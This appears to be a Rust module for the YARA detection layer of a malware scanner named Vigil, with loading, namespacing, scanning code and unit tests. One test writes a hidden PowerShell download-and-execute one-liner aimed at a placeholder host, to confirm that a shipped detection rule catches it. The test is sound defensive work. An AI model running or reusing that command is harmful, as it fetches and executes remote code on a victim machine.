//! YARA rule engine (the third detection layer, after hash list and heuristics).
//!
//! Rules are plain `.yar` / `.yara` text files. They are read from a `rules/` folder next to the program
//! (and from `rules/` in the Vigil data folder, so users can add their own without admin rights),
//! compiled once at start-up, and shared by all scan threads.

use std::path::{Path, PathBuf};
use std::time::Duration;
use walkdir::WalkDir;
use yara_x::{Compiler, Rules, Scanner, SourceCode};

/// Files bigger than this are not scanned with YARA (keeps scans fast).
pub const YARA_SIZE_CAP: u64 = 64 * 1024 * 1024;
/// A single file may not take longer than this.
const SCAN_TIMEOUT: Duration = Duration::from_secs(5);
/// At most this many rule names are written into one threat reason.
const MAX_NAMES: usize = 3;

/// Rule files below a folder with this name are "community" rules (downloaded, not written by us).
const COMMUNITY_DIR_NAME: &str = crate::rules_update::COMMUNITY_DIR;

pub struct YaraHit {
    pub names: Vec<String>,
    /// At least one of the matching rules comes from a community rule package.
    pub community: bool,
}

pub struct YaraEngine {
    rules: Option<Rules>,
    /// Namespaces that hold community rules.
    community_ns: std::collections::HashSet<String>,
    /// Number of compiled rules.
    pub rule_count: usize,
    /// Number of rule files that were read.
    pub file_count: usize,
    /// Human-readable problems (unreadable file, syntax error). Good rules in other files still work.
    pub errors: Vec<String>,
}

impl YaraEngine {
    /// An engine without rules (YARA layer switched off).
    #[allow(dead_code)]
    pub fn empty() -> Self {
        Self { rules: None, community_ns: Default::default(), rule_count: 0, file_count: 0, errors: Vec::new() }
    }

    /// Folders that are searched for rule files: `<folder of the .exe>/rules`, `<data dir>/rules`
    /// and, for `cargo run`, `./rules`.
    pub fn default_dirs(data_dir: &Path) -> Vec<PathBuf> {
        let mut v = Vec::new();
        if let Some(exe_dir) = std::env::current_exe().ok().and_then(|p| p.parent().map(|d| d.to_path_buf())) {
            v.push(exe_dir.join("rules"));
        }
        v.push(data_dir.join("rules"));
        v.push(PathBuf::from("rules"));
        v.retain(|p| p.is_dir());
        let mut seen = std::collections::HashSet::new();
        v.retain(|p| seen.insert(std::fs::canonicalize(p).unwrap_or_else(|_| p.clone())));
        v
    }

    /// Compile every `.yar` / `.yara` file found in `dirs` (sub-folders included).
    pub fn load(dirs: &[PathBuf]) -> Self {
        let mut compiler = Compiler::new();
        let mut errors = Vec::new();
        let mut file_count = 0usize;
        let mut community_ns = std::collections::HashSet::new();

        for dir in dirs {
            let mut files: Vec<PathBuf> = WalkDir::new(dir)
                .max_depth(4)
                .follow_links(false)
                .into_iter()
                .filter_map(|e| e.ok())
                .filter(|e| e.file_type().is_file())
                .map(|e| e.into_path())
                .filter(|p| {
                    p.extension()
                        .map(|e| {
                            let e = e.to_string_lossy().to_lowercase();
                            e == "yar" || e == "yara"
                        })
                        .unwrap_or(false)
                })
                .collect();
            files.sort();
            for path in files {
                let name = path.display().to_string();
                let text = match std::fs::read(&path) {
                    Ok(b) => crate::store::decode_text(&b),
                    Err(e) => {
                        errors.push(format!("{name}: {e}"));
                        continue;
                    }
                };
                file_count += 1;
                // one namespace per file, so the same rule name in two files does not clash
                let is_community = path.components().any(|c| c.as_os_str() == COMMUNITY_DIR_NAME);
                let ns = format!("{}{file_count}", if is_community { "c" } else { "f" });
                if is_community {
                    community_ns.insert(ns.clone());
                }
                compiler.new_namespace(&ns);
                if let Err(e) = compiler.add_source(SourceCode::from(text.as_str()).with_origin(&name)) {
                    // keep it short: first line of the report
                    let first = e.to_string().lines().next().unwrap_or("syntax error").to_string();
                    errors.push(format!("{name}: {first}"));
                }
            }
        }

        let rules = compiler.build();
        let rule_count = rules.iter().count();
        Self { rules: if rule_count > 0 { Some(rules) } else { None }, community_ns, rule_count, file_count, errors }
    }

    pub fn is_empty(&self) -> bool {
        self.rules.is_none()
    }

    /// Scan one file. Returns the names of the matching rules (at most a few), or `None` if nothing matched.
    #[allow(dead_code)]
    pub fn scan_file(&self, path: &Path) -> Option<Vec<String>> {
        self.scan_file_hit(path).map(|h| h.names)
    }

    /// Like `scan_file`, and also says whether a community rule matched.
    pub fn scan_file_hit(&self, path: &Path) -> Option<YaraHit> {
        let rules = self.rules.as_ref()?;
        let mut scanner = Scanner::new(rules);
        scanner.set_timeout(SCAN_TIMEOUT);
        let results = scanner.scan_file(path).ok()?;
        let mut names = Vec::new();
        let mut community = false;
        for r in results.matching_rules() {
            if self.community_ns.contains(r.namespace()) {
                community = true;
            }
            if names.len() < MAX_NAMES {
                names.push(r.identifier().to_string());
            }
        }
        if names.is_empty() {
            None
        } else {
            Some(YaraHit { names, community })
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    fn temp_dir(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("vigil_yara_{name}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn loads_rules_and_matches() {
        let d = temp_dir("match");
        fs::write(
            d.join("test.yar"),
            r#"rule Vigil_Test_Marker { strings: $a = "VIGIL-YARA-TEST-STRING" condition: $a }"#,
        )
        .unwrap();
        let engine = YaraEngine::load(&[d.clone()]);
        assert_eq!(engine.rule_count, 1);
        assert!(engine.errors.is_empty());

        let hit = d.join("hit.bin");
        fs::write(&hit, b"xx VIGIL-YARA-TEST-STRING xx").unwrap();
        let miss = d.join("miss.bin");
        fs::write(&miss, b"nothing to see here").unwrap();
        assert_eq!(engine.scan_file(&hit), Some(vec!["Vigil_Test_Marker".to_string()]));
        assert_eq!(engine.scan_file(&miss), None);
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn broken_rule_file_does_not_disable_good_ones() {
        let d = temp_dir("broken");
        fs::write(d.join("bad.yar"), "rule Broken { condition: this is not yara").unwrap();
        fs::write(d.join("good.yara"), r#"rule Good { strings: $a = "GOODSTRING" condition: $a }"#).unwrap();
        fs::write(d.join("ignored.txt"), "rule Ignored { condition: true }").unwrap();
        let engine = YaraEngine::load(&[d.clone()]);
        assert_eq!(engine.file_count, 2);
        assert_eq!(engine.rule_count, 1);
        assert_eq!(engine.errors.len(), 1);
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn same_rule_name_in_two_files_is_fine() {
        let d = temp_dir("dup");
        fs::write(d.join("a.yar"), r#"rule Same { strings: $a = "AAA111" condition: $a }"#).unwrap();
        fs::write(d.join("b.yar"), r#"rule Same { strings: $a = "BBB222" condition: $a }"#).unwrap();
        let engine = YaraEngine::load(&[d.clone()]);
        assert_eq!(engine.rule_count, 2);
        assert!(engine.errors.is_empty());
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn empty_engine_matches_nothing() {
        let engine = YaraEngine::empty();
        assert!(engine.is_empty());
        assert_eq!(engine.scan_file(Path::new("/nonexistent")), None);
    }

    #[test]
    fn shipped_rules_compile_and_work() {
        let engine = YaraEngine::load(&[PathBuf::from("rules")]);
        assert!(engine.errors.is_empty(), "errors: {:?}", engine.errors);
        assert!(engine.rule_count >= 5);
        let d = temp_dir("shipped");
        let ps = d.join("evil.ps1");
        fs::write(
            &ps,
            "powershell -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')\"",
        )
        .unwrap();
        assert_eq!(engine.scan_file(&ps), Some(vec!["Script_PowerShell_Hidden_Downloader".to_string()]));
        let marker = d.join("m.txt");
        fs::write(&marker, "VIGIL-YARA-TEST-STRING").unwrap();
        assert_eq!(engine.scan_file(&marker), Some(vec!["Vigil_Test_Marker".to_string()]));
        let normal = d.join("n.ps1");
        fs::write(&normal, "Get-ChildItem | Sort-Object Length").unwrap();
        assert_eq!(engine.scan_file(&normal), None);
        let _ = fs::remove_dir_all(&d);
    }
}

#[cfg(test)]
mod forge_probe {
    use super::*;
    // Manual probe, not part of the normal test run: VIGIL_FORGE_DIR=<dir with .yar> cargo test forge_probe -- --ignored --nocapture
    #[test]
    #[ignore]
    fn forge_load_and_scan_speed() {
        let dir = PathBuf::from(std::env::var("VIGIL_FORGE_DIR").unwrap());
        let t = std::time::Instant::now();
        let e = YaraEngine::load(&[dir]);
        println!("load: {:?}, rules {}, files {}, errors {:?}", t.elapsed(), e.rule_count, e.file_count, e.errors.iter().take(5).collect::<Vec<_>>());
        let sample = std::env::current_exe().unwrap();
        let t = std::time::Instant::now();
        let mut n = 0;
        for _ in 0..20 {
            let _ = e.scan_file(&sample);
            n += 1;
        }
        let md = std::fs::metadata(&sample).unwrap().len();
        println!("scan {} x {} MB: {:?}", n, md / 1_000_000, t.elapsed());
        let small = std::path::Path::new("Cargo.toml");
        let t = std::time::Instant::now();
        for _ in 0..200 {
            let _ = e.scan_file(small);
        }
        println!("200 small file scans: {:?}", t.elapsed());
    }
}
